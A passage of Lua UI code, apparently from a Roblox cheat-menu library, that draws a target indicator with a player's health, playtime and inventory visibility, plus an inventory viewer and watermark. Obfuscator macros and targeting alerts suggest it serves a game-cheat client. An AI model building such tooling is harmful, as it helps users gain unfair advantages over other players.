                local Now = os.clock()
                local Delta = Now - Last
                Last = Now

                local Game = Library.PlaytimeData[Library.PlaytimeKey]
                if not Game then
                    Game = { }
                    Library.PlaytimeData[Library.PlaytimeKey] = Game
                end

                for _, Plr in Players:GetPlayers() do
                    local Id = tostring(Plr.UserId)
                    Game[Id] = (Game[Id] or 0) + Delta
                end

                if Now - Saved >= 30 then
                    Saved = Now
                    Library.PlaytimeSave()
                end
            end
        end)

        local HealthNames = { "Health", "health", "HP", "hp", "CurrentHealth", "currentHealth", "Hp" }
        local MaxHealthNames = { "MaxHealth", "maxHealth", "MaxHP", "maxHP", "MaxHp", "maxHp" }

        local ReadNumber = function(Object, Names)
            for _, Name in Names do
                local Attribute = Object:GetAttribute(Name)
                if type(Attribute) == "number" then
                    return Attribute
                end

                local Child = Object:FindFirstChild(Name)
                if Child and (Child:IsA("NumberValue") or Child:IsA("IntValue")) then
                    return Child.Value
                end
            end
        end

        Library.GetHealth = function(self, Player)
            if not Player then
                return nil
            end

            local Character = Player.Character
            local Humanoid = Character and Character:FindFirstChildOfClass("Humanoid")

            local Sources = { }
            if Character then TableInsert(Sources, Character) end
            if Humanoid then TableInsert(Sources, Humanoid) end
            TableInsert(Sources, Player)

            local Health, Max
            for _, Source in Sources do
                Health = ReadNumber(Source, HealthNames)
                if Health then
                    Max = ReadNumber(Source, MaxHealthNames)
                    break
                end
            end

            if not Health then
                if not Humanoid then
                    return nil
                end
                Health = Humanoid.Health
            end

            Max = Max or (Humanoid and Humanoid.MaxHealth) or 100
            if Max <= 0 then Max = 100 end
            if Health > Max then Max = Health end

            return Health, Max
        end

        Library.PlayerIndicator = function(self)
            local Indicator = {
                Player = nil,
                HealthKey = nil,
                Enabled = true,
                HideNoTarget = false,
                Follow = false,
                OffScreen = false
            }

            local AVATAR = 46

            Library.NoTargetImage = Library.NoTargetImage or "rbxassetid://76663710403159"

            local Items = Library:CreatePanel("Indicator", 230, UDim2New(0.014, 0, 0.55, 0), nil, Vector2New(200, 120)) do

                local PanelPad = Items["Content"].Instance:FindFirstChildOfClass("UIPadding")
                if PanelPad then
                    PanelPad.PaddingTop = UDimNew(0, 13)
                    PanelPad.PaddingBottom = UDimNew(0, 3)
                end

                Items["Holder"] = Instances:Create("Frame", {
                    Parent = Items["Content"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 100),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                local FakePage = setmetatable({
                    Window = nil,
                    Items = { PageContent = Items["Holder"] },
                    SubPages = { }
                }, Library.Pages)

                local Section = Library.Pages.Section(FakePage, {Name = "Info", NoAccentScroll = true})
                Section.Items["Outline"].Instance.Size = UDim2New(1, 0, 0, 100)
                Items["Section"] = Section

                -- no scrollbar in the indicator (removes the black line next to the health bar)
                do
                    local Scroller = Section.Items["Elements"].Instance
                    Scroller.ScrollBarThickness = 0
                    Scroller.ScrollingEnabled = false
                    Scroller.Size = UDim2New(1, 0, 1, -(Library.SectionHeader + 2))
                end

                local ElementsHolder = Section.Items["ElementsHolder"].Instance
                local FitSection = function()
                    -- FIX: antes sobraban ~11px abajo. Altura real = header + padding + contenido + padding inferior
                    local Height = ElementsHolder.AbsoluteSize.Y + Library.SectionHeader + 10
                    Section.Items["Outline"].Instance.Size = UDim2New(1, 0, 0, Height)
                    Items["Holder"].Instance.Size = UDim2New(1, 0, 0, Height + 2)
                end
                Library:Connect(ElementsHolder:GetPropertyChangedSignal("AbsoluteSize"), FitSection)

                -- FIX: menos hueco entre la fila del avatar y la barra (antes 14px)
                local IndicatorList = ElementsHolder:FindFirstChildOfClass("UIListLayout")
                if IndicatorList then
                    IndicatorList.Padding = UDimNew(0, 4)
                end
                task.defer(FitSection)

                Items["Row"] = Instances:Create("Frame", {
                    Parent = ElementsHolder,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    LayoutOrder = 1,
                    Size = UDim2New(1, 0, 0, AVATAR),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Avatar"] = Instances:Create("ImageLabel", {
                    Parent = Items["Row"].Instance,
                    Name = "\0",
                    Size = UDim2New(0, AVATAR, 0, AVATAR),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    Image = Library.NoTargetImage,
                    BackgroundTransparency = 1,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Name"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Row"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "no target",
                    Position = UDim2New(0, AVATAR + 8, 0, 0),
                    Size = UDim2New(1, -(AVATAR + 8), 0, 14),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextTruncate = Enum.TextTruncate.AtEnd,
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Stats"] = { }
                for Index, Label in { "Playtime", "Health", "Inventory" } do
                    local Y = 3 + (Index == 2 and 1 or Index) * 14
                    local RowShown = Index == 2
                    Instances:Create("TextLabel", {
                        Theme = {TextColor3 = "Text"},
                        Parent = Items["Row"].Instance,
                        Name = "\0",
                        FontFace = Library.MenuFont,
                        TextColor3 = Library.Theme["Text"],
                        BorderColor3 = FromRGB(0, 0, 0),
                        Text = Label,
                        Visible = RowShown,
                        Position = UDim2New(0, AVATAR + 8, 0, Y),
                        Size = UDim2New(0.5, -(AVATAR + 8) / 2, 0, 14),
                        BackgroundTransparency = 1,
                        TextXAlignment = Enum.TextXAlignment.Left,
                        BorderSizePixel = 0,
                        TextSize = 12,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })

                    Items["Stats"][Index] = Instances:Create("TextLabel", {
                        Theme = {TextColor3 = "Text"},
                        Parent = Items["Row"].Instance,
                        Name = "\0",
                        FontFace = Library.MenuFont,
                        TextColor3 = Library.Theme["Text"],
                        BorderColor3 = FromRGB(0, 0, 0),
                        Text = "-",
                        Visible = RowShown,
                        AnchorPoint = Vector2New(1, 0),
                        Position = UDim2New(1, 0, 0, Y),
                        Size = UDim2New(0.5, -(AVATAR + 8) / 2, 0, 14),
                        BackgroundTransparency = 1,
                        TextXAlignment = Enum.TextXAlignment.Right,
                        TextTruncate = Enum.TextTruncate.AtEnd,
                        BorderSizePixel = 0,
                        TextSize = 12,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })
                end

                Items["Stats"][3]:ChangeItemTheme({TextColor3 = function()
                    return Indicator.InventoryVisible and Library.Theme["Accent"] or Library.Theme["Text"]
                end})

                -- wrapper gives the health bar free space around its borders
                Items["BarHolder"] = Instances:Create("Frame", {
                    Parent = ElementsHolder,
                    Name = "\0",
                    LayoutOrder = 2,
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 18),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Bar"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Element 2"},
                    Parent = Items["BarHolder"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0.5, 0.5),
                    Position = UDim2New(0.5, 0, 0.5, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -10, 0, 12),
                    BorderSizePixel = 0,
                    ClipsDescendants = true,
                    BackgroundColor3 = Library.Theme["Element 2"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Bar"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Bar"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Bar"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Items["Fill"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Accent"},
                    Parent = Items["Bar"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 0, 1, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Accent"]
                })  Items["Fill"]:AddToTheme({BackgroundColor3 = "Accent"})

                Instances:Create("UIGradient", {
                    Parent = Items["Fill"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Library:OutlineTexts(Items["Holder"].Instance)

                do
                    local Title = Section.Items["Text"].Instance
                    Title.TextStrokeTransparency = 1
                    local Pad = Title:FindFirstChildOfClass("UIPadding")
                    if Pad then
                        Pad.PaddingLeft = UDimNew(0, 7)
                        Pad.PaddingRight = UDimNew(0, 7)
                    end
                end

                FitSection()
            end

            function Indicator:Apply()

                Items["Panel"].Instance.Visible = Indicator.Enabled and not Indicator.OffScreen
            end

            function Indicator:SetHideNoTarget()
                Indicator:Apply()
            end

            function Indicator:UpdatePlaytime()
                local Text = "-"

                if Indicator.Player then
                    local Seconds = Library:GetPlaytime(Indicator.Player)

                    if Indicator.InfoPlaytime and Indicator.InfoPlaytime > Seconds then
                        Seconds = Indicator.InfoPlaytime
                    end

                    if Seconds > 0 then
                        Text = Library:FormatDuration(Seconds)
                    end
                end

                Items["Stats"][1].Instance.Text = Text
            end

            function Indicator:SetInfo(Info)
                Info = Info or { }
                local Stats = Items["Stats"]

                Indicator.InfoPlaytime = (Info.Playtime and not Info.PlaytimeSession) and (Info.Playtime * 60) or nil
                Indicator:UpdatePlaytime()

                Indicator.InventoryVisible = Info.Visible == true
                Stats[3].Instance.Text = Info.Visible == nil and "-" or (Info.Visible and "Visible" or "Hidden")
                Stats[3].Instance.TextColor3 = Indicator.InventoryVisible and Library.Theme["Accent"] or Library.Theme["Text"]
            end

            function Indicator:SetPlayer(Player)
                Indicator.Player = Player
                Indicator.HealthKey = nil
                Indicator.HealthOverride = nil
                Indicator.FollowPos = nil
                if Library.InventoryObj then
                    Library.InventoryObj:Apply()
                end

                if Player then
                    Items["Name"].Instance.Text = (Player.DisplayName ~= Player.Name) and (Player.DisplayName .. " (@" .. Player.Name .. ")") or Player.Name
                    Items["Avatar"].Instance.Image = StringFormat("rbxthumb://type=AvatarHeadShot&id=%d&w=100&h=100", Player.UserId)
                    Indicator:UpdatePlaytime()
                else
                    Items["Name"].Instance.Text = "no target"
                    Items["Avatar"].Instance.Image = Library.NoTargetImage
                    Indicator:SetInfo(nil)
                end
                Indicator:Apply()
            end

            function Indicator:SetVisibility(Bool)
                Indicator.Enabled = Bool
                Indicator:Apply()
            end

            Library:Connect(RunService.RenderStepped, function(Delta)
                LPH_ATTRIBUTES(VM(NONE))
                if not Indicator.Follow then
                    return
                end

                local Panel = Items["Panel"].Instance

                if not Indicator.Player then
                    if Indicator.OffScreen then
                        Indicator.OffScreen = false
                        Indicator:Apply()
                    end
                    if Indicator.FollowPos then
                        Indicator.FollowPos = nil
                        if Indicator.HomePosition then
                            Panel.Position = Indicator.HomePosition
                        end
                    end
                    return
                end

                local Camera = Workspace.CurrentCamera
                local Character = Indicator.Player.Character
                local Root = Character and Character:FindFirstChild("HumanoidRootPart")
                if not Camera or not Root then
                    if not Indicator.OffScreen then
                        Indicator.OffScreen = true
                        Indicator:Apply()
                    end
                    return
                end

                local Size = Character:GetExtentsSize()
                local World = Root.Position
                    + Camera.CFrame.RightVector * (Size.X * 0.5 * 0.7)
                    - Vector3.new(0, Size.Y * 0.5 * 0.75, 0)

                local Point, OnScreen = Camera:WorldToViewportPoint(World)
                if not OnScreen or Point.Z <= 0 then
                    if not Indicator.OffScreen then
                        Indicator.OffScreen = true
                        Indicator:Apply()
                    end
                    return
                end

                if Indicator.OffScreen then
                    Indicator.OffScreen = false
                    Indicator.FollowPos = nil
                    Indicator:Apply()
                end

                local Viewport = Camera.ViewportSize
                local PanelSize = Panel.AbsoluteSize
                local Target = Vector2New(
                    MathClamp(Point.X - 10, 0, math.max(Viewport.X - PanelSize.X, 0)),
                    MathClamp(Point.Y - 10, 0, math.max(Viewport.Y - PanelSize.Y, 0))
                )

                local Alpha = 1 - math.exp(-(Delta or 0.016) * 14)
                Indicator.FollowPos = Indicator.FollowPos and Indicator.FollowPos:Lerp(Target, Alpha) or Target

                Panel.AnchorPoint = Vector2New(0, 0)
                Panel.Position = UDim2FromOffset(MathFloor(Indicator.FollowPos.X + 0.5), MathFloor(Indicator.FollowPos.Y + 0.5))
            end)

            local LastSecond = 0
            local LastHealthPoll = 0
            Library:Connect(RunService.RenderStepped, function()
                LPH_ATTRIBUTES(VM(NONE))

                local Now = os.clock()
                if Now - LastSecond >= 1 then
                    LastSecond = Now
                    Indicator:UpdatePlaytime()
                end

                -- PERF: poll health 10x per second instead of every frame
                if Now - LastHealthPoll < 0.1 then
                    return
                end
                LastHealthPoll = Now

                local Health, Max
                if Indicator.HealthOverride then
                    Health, Max = Indicator.HealthOverride[1], Indicator.HealthOverride[2]
                else
                    Health, Max = Library:GetHealth(Indicator.Player)
                end

                local Key = Health and (MathFloor(Health) .. "/" .. MathFloor(Max)) or "none"
                if Key == Indicator.HealthKey then
                    return
                end
                Indicator.HealthKey = Key

                local Ratio = Health and MathClamp(Health / math.max(Max, 1), 0, 1) or 0

                Items["Stats"][2].Instance.Text = Health and (MathFloor(Health) .. "/" .. MathFloor(Max)) or "-"
                Items["Fill"]:Tween(TweenInfo.new(0.2, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {
                    Size = UDim2New(Ratio, 0, 1, 0)
                })
            end)

            Library.IndicatorObj = Indicator
            return Indicator
        end

        Library.ChillBg = FromRGB(26, 28, 46)
        Library.ChillBox = FromRGB(21, 23, 38)
        Library.ChillCell = FromRGB(37, 40, 66)
        Library.ChillStroke = FromRGB(60, 64, 106)

        Library.FormatNumber = function(self, Number)
            local Text = tostring(MathFloor(Number + 0.5))
            while true do
                local Count
                Text, Count = StringGSub(Text, "^(-?%d+)(%d%d%d)", "%1,%2")
                if Count == 0 then
                    break
                end
            end
            return Text
        end

        Library.InventoryViewer = function(self)
            local Viewer = {
                Enabled = true,
                HasTarget = false,
                Player = nil,
                Signature = nil,
                Cells = { },
                Count = 0,
                Total = nil
            }

            local CELL, GAP = 72, 5
            local GRID_PAD = 3
            local TITLE_PAD = 7
            local MAX_COLS, MAX_ROWS = 4, 4
            local MIN_WIDTH = 300
            local ICON = 52

            local EXTRA_W = 46

            local Items = Library:CreatePanel("Inventory Viewer", MIN_WIDTH, UDim2New(0.014, 0, 0.04, 0), nil, nil, true) do
                Items["Panel"].Instance.Visible = false

                local PanelPad = Items["Content"].Instance:FindFirstChildOfClass("UIPadding")
                if PanelPad then
                    PanelPad.PaddingTop = UDimNew(0, 13)
                end

                Items["Holder"] = Instances:Create("Frame", {
                    Parent = Items["Content"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 130),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                local FakePage = setmetatable({
                    Window = nil,
                    Items = { PageContent = Items["Holder"] },
                    SubPages = { }
                }, Library.Pages)

                local Section = Library.Pages.Section(FakePage, {Name = "Info"})
                Section.Items["Outline"].Instance.Size = UDim2New(1, 0, 0, 130)
                Items["Section"] = Section

                local CleanTitle = function()
                    local Title = Section.Items["Text"].Instance
                    Title.TextStrokeTransparency = 1
                    local Pad = Title:FindFirstChildOfClass("UIPadding")
                    if Pad then
                        Pad.PaddingLeft = UDimNew(0, TITLE_PAD)
                        Pad.PaddingRight = UDimNew(0, TITLE_PAD)
                    end
                end
                CleanTitle()
                Items["CleanTitle"] = CleanTitle

                local ElementsHolder = Section.Items["ElementsHolder"].Instance
                local FitSection = function()
                    local Height = ElementsHolder.AbsoluteSize.Y + 34 + (Library.SectionHeader - 6)
                    Section.Items["Outline"].Instance.Size = UDim2New(1, 0, 0, Height)
                    Items["Holder"].Instance.Size = UDim2New(1, 0, 0, Height + 2)
                end
                Library:Connect(ElementsHolder:GetPropertyChangedSignal("AbsoluteSize"), FitSection)

                Items["Row"] = Instances:Create("Frame", {
                    Parent = ElementsHolder,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    LayoutOrder = 1,
                    Size = UDim2New(1, 0, 0, 14),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["PlayerName"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Row"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "no target",
                    Size = UDim2New(1, 0, 1, 0),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextTruncate = Enum.TextTruncate.AtEnd,
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Header"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Row"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    Visible = false,
                    AnchorPoint = Vector2New(1, 0),
                    Position = UDim2New(1, 0, 0, 0),
                    Size = UDim2New(0.5, 0, 1, 0),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Right,
                    TextTruncate = Enum.TextTruncate.AtEnd,
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Empty"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = ElementsHolder,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "None",
                    LayoutOrder = 2,
                    Size = UDim2New(1, 0, 0, 14),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Grid"] = Instances:Create("ScrollingFrame", {
                    Theme = {ScrollBarImageColor3 = "Accent"},
                    Parent = ElementsHolder,
                    Name = "\0",
                    Active = true,
                    AutomaticCanvasSize = Enum.AutomaticSize.Y,
                    CanvasSize = UDim2New(0, 0, 0, 0),
                    ScrollBarImageColor3 = Library.Theme["Accent"],
                    ScrollBarThickness = 4,
                    ScrollingDirection = Enum.ScrollingDirection.Y,
                    LayoutOrder = 3,
                    Size = UDim2New(0, CELL, 0, CELL),
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Grid"].Instance,
                    Name = "\0",
                    PaddingLeft = UDimNew(0, GRID_PAD),
                    PaddingRight = UDimNew(0, GRID_PAD),
                    PaddingTop = UDimNew(0, GRID_PAD),
                    PaddingBottom = UDimNew(0, GRID_PAD)
                })

                Instances:Create("UIGridLayout", {
                    Parent = Items["Grid"].Instance,
                    Name = "\0",
                    CellSize = UDim2New(0, CELL, 0, CELL),
                    CellPadding = UDim2New(0, GAP, 0, GAP),
                    SortOrder = Enum.SortOrder.LayoutOrder
                })

                Items["FitSection"] = FitSection
            end

            function Viewer:Layout()
                local N = Viewer.Count
                local Cols = N == 0 and 1 or math.min(MAX_COLS, N)
                local Rows = N == 0 and 0 or math.ceil(N / Cols)
                local VisibleRows = math.min(MAX_ROWS, Rows)
                local NeedScroll = Rows > MAX_ROWS

                local GridW = Cols * CELL + (Cols - 1) * GAP + GRID_PAD * 2
                local GridH = VisibleRows * CELL + math.max(VisibleRows - 1, 0) * GAP + GRID_PAD * 2
                local ScrollW = NeedScroll and 8 or 0

                Items["Grid"].Instance.Visible = N > 0
                Items["Empty"].Instance.Visible = N == 0
                Items["Grid"].Instance.ScrollBarThickness = NeedScroll and 4 or 0
                Items["Grid"].Instance.Size = UDim2New(0, GridW + ScrollW, 0, GridH)

                Items["Grid"].Instance:FindFirstChildOfClass("UIGridLayout").FillDirectionMaxCells = Cols

                local Width = math.max(MIN_WIDTH, GridW + ScrollW + EXTRA_W)
                Items["Panel"].Instance.Size = UDim2New(0, Width, 0, 0)

                Items["FitSection"]()
            end

            local ClearCells = function()
                for _, Cell in Viewer.Cells do
                    Cell:Clean()
                end
                Viewer.Cells = { }
            end

            function Viewer:SetPlayer(Player)
                Viewer.Player = Player
                Viewer.HasTarget = Player ~= nil
                Items["PlayerName"].Instance.Text = Player and Player.Name or "no target"
                Viewer:Apply()
            end

            function Viewer:SetItems(List, Total)
                List = List or { }

                local Parts = { }
                for Index, Value in List do
                    Parts[Index] = Value.Name .. "|" .. tostring(Value.Icon or "") .. "|" .. tostring(Value.Count or "")
                end
                local Signature = TableConcat(Parts, ";") .. "#" .. tostring(Total)

                if Signature == Viewer.Signature then
                    return
                end
                Viewer.Signature = Signature

                Viewer.Count = #List
                Viewer.Total = Total

                ClearCells()

                for Index, Value in List do
                    local Cell = Instances:Create("Frame", {
                        Parent = Items["Grid"].Instance,
                        Name = "\0",
                        LayoutOrder = Index,
                        BorderSizePixel = 0,
                        BackgroundTransparency = 1,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })

                    if Library.InventoryCellOutline ~= false then
                        Instances:Create("UIStroke", {
                            Theme = {Color = "Outline"},
                            Parent = Cell.Instance,
                            Name = "\0",
                            Color = Library.Theme["Outline"],
                            Transparency = 0.5,
                            LineJoinMode = Enum.LineJoinMode.Miter,
                            ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                        })
                    end

                    if Value.Icon and Value.Icon ~= "" then

                        Instances:Create("ImageLabel", {
                            Parent = Cell.Instance,
                            Name = "\0",
                            AnchorPoint = Vector2New(0.5, 0.5),
                            Position = UDim2New(0.5, 0, 0.5, 0),
                            Size = UDim2New(0, ICON, 0, ICON),
                            BackgroundTransparency = 1,
                            BorderSizePixel = 0,
                            ScaleType = Enum.ScaleType.Fit,
                            Image = Value.Icon,
                            BackgroundColor3 = FromRGB(255, 255, 255)
                        })
                    else

                        Instances:Create("TextLabel", {
                            Theme = {TextColor3 = "Text"},
                            Parent = Cell.Instance,
                            Name = "\0",
                            FontFace = Library.MenuFont,
                            TextColor3 = Library.Theme["Text"],
                            Text = Value.Name,
                            AnchorPoint = Vector2New(0.5, 0.5),
                            Position = UDim2New(0.5, 0, 0.5, 0),
                            Size = UDim2New(1, -8, 1, -8),
                            BackgroundTransparency = 1,
                            TextXAlignment = Enum.TextXAlignment.Center,
                            TextYAlignment = Enum.TextYAlignment.Center,
                            TextWrapped = true,
                            TextTruncate = Enum.TextTruncate.AtEnd,
                            BorderSizePixel = 0,
                            TextSize = 12,
                            BackgroundColor3 = FromRGB(255, 255, 255)
                        })
                    end

                    if Value.Count and Value.Count > 1 then
                        Instances:Create("TextLabel", {
                            Theme = {TextColor3 = "Text"},
                            Parent = Cell.Instance,
                            Name = "\0",
                            FontFace = Library.MenuFont,
                            TextColor3 = Library.Theme["Text"],
                            Text = "x" .. Library:FormatNumber(Value.Count),
                            AnchorPoint = Vector2New(1, 0),
                            Position = UDim2New(1, -3, 0, 2),
                            Size = UDim2New(0.7, 0, 0, 12),
                            BackgroundTransparency = 1,
                            TextXAlignment = Enum.TextXAlignment.Right,
                            BorderSizePixel = 0,
                            TextSize = 11,
                            ZIndex = 2,
                            BackgroundColor3 = FromRGB(255, 255, 255)
                        })
                    end

                    Cell.Instance.Parent = Items["Grid"].Instance
                    TableInsert(Viewer.Cells, Cell)
                end

                Library:OutlineTexts(Items["Grid"].Instance)
                Viewer:Layout()
            end

            function Viewer:Apply()
                local Indicator = Library.IndicatorObj
                local Target = Viewer.Player or (Indicator and Indicator.Player)

                if not Viewer.Player then
                    Items["PlayerName"].Instance.Text = Target and Target.Name or "no target"
                end

                Items["Panel"].Instance.Visible = Viewer.Enabled
            end

            function Viewer:SetVisibility(Bool)
                Viewer.Enabled = Bool
                Viewer:Apply()
            end

            function Viewer:SetTarget(Bool)
                Viewer.HasTarget = Bool and true or false
                Viewer:Apply()
            end

            function Viewer:SetHideNoTarget()
                Viewer:Apply()
            end

            Library:OutlineTexts(Items["Holder"].Instance)
            Items["CleanTitle"]()
            Viewer:Layout()

            Library.InventoryObj = Viewer
            Library.HotbarObj = Viewer
            return Viewer
        end

        Library.Hotbar = Library.InventoryViewer

        Library.Alert = function(self, Kind, Text, Duration)
            if Kind == "killed" then
                return
            end

            local Colors = {
                targetted = Library.Theme.Accent,
                untargetted = Library.Theme.Accent,
                error = FromRGB(255, 70, 70)
            }

            task.spawn(function()
                Library:Notification(StringFormat("%s (%s)", Kind, tostring(Text)), Duration or 4, Colors[Kind] or Library.Theme.Accent)
            end)
        end

        Library.Watermark = function(self, Name, Icon)
            local Watermark = { }

            local Items = { } do
                Items["Watermark"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Background"},
                    Parent = Library.Holder.Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    AnchorPoint = Vector2New(1, 0),
                    Position = UDim2New(1, -10, 0, 34),
                    Size = UDim2New(0, 0, 0, 53),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    BackgroundColor3 = Library.Theme["Background"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Watermark"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Watermark"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Watermark"].Instance,
                    Name = "\0",
                    PaddingTop = UDimNew(0, 10),
                    PaddingBottom = UDimNew(0, 10),
                    PaddingRight = UDimNew(0, 10),
                    PaddingLeft = UDimNew(0, 10)
                })

                Items["Liner"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Accent"},
                    Parent = Items["Watermark"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(1, 0),
                    Position = UDim2New(1, 1, 0, 0),
                    Size = UDim2New(1, 2, 0, 2),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Accent"]
                })

                Instances:Create("ImageLabel", {
                    Theme = {ImageColor3 = "Glow"},
                    Parent = Items["Liner"].Instance,
                    Name = "\0",
                    ImageColor3 = Library.Theme["Glow"],
                    ScaleType = Enum.ScaleType.Slice,
                    ImageTransparency = Library.GlowTransparency,
                    Size = UDim2New(1, 25, 1, 25),
                    AnchorPoint = Vector2New(0.5, 0.5),
                    Image = "http://www.roblox.com/asset/?id=18245826428",
                    BackgroundTransparency = 1,
                    Position = UDim2New(0.5, 0, 0.5, 0),
                    BorderSizePixel = 0,
                    SliceCenter = Rect.new(Vector2.new(21, 21), Vector2.new(79, 79))
                })

                Items["Inline"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Inline"},
                    Parent = Items["Watermark"].Instance,
                    Name = "\0",
                    Size = UDim2New(0, 0, 0, 25),
                    Position = UDim2New(0, 0, 0, 6),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    BackgroundColor3 = Library.Theme["Inline"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Inline"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Inline"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Items["Holder"] = Instances:Create("Frame", {
                    Parent = Items["Inline"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    Size = UDim2New(0, 0, 1, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIListLayout", {
